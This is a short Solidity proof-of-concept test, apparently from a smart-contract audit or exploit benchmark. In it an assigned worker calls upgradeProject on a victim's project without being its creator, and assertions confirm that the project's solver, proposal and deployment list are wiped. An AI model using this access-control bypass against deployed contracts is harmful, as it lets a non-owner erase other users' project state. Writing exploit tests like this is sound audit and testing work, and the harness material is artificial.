// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_146_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address attacker = address(0xBAD);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        bytes32 pid = bytes32(uint256(0x1234));

        // Victim creates a project with a private deployment request (worker assigned)
        vm.prank(victim);
        blueprint.createProjectIDAndPrivateDeploymentRequest(
            pid, "proposal", workerAddress, "https://example.com"
        );

        // Confirm deployment data is stored
        (, , bytes32[] memory listBefore) = blueprint.getProjectInfo(pid);
        assertEq(listBefore.length, 1, "deployment list should exist before attack");

        // Attacker (assigned worker) calls upgradeProject despite not being creator
        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", pid);
        bool ok = _bypass("workerResetsProject", address(blueprint), data);
        assertTrue(ok, "bypass failed: upgradeProject should succeed for non-owner");

        // Assert project state was erased
        (address solver, bytes32 propId, bytes32[] memory listAfter) = blueprint.getProjectInfo(pid);
        assertEq(solver, address(0), "solver not reset");
        assertEq(propId, bytes32(0), "proposal not reset");
        assertEq(listAfter.length, 0, "deployment list not reset");
    }
}
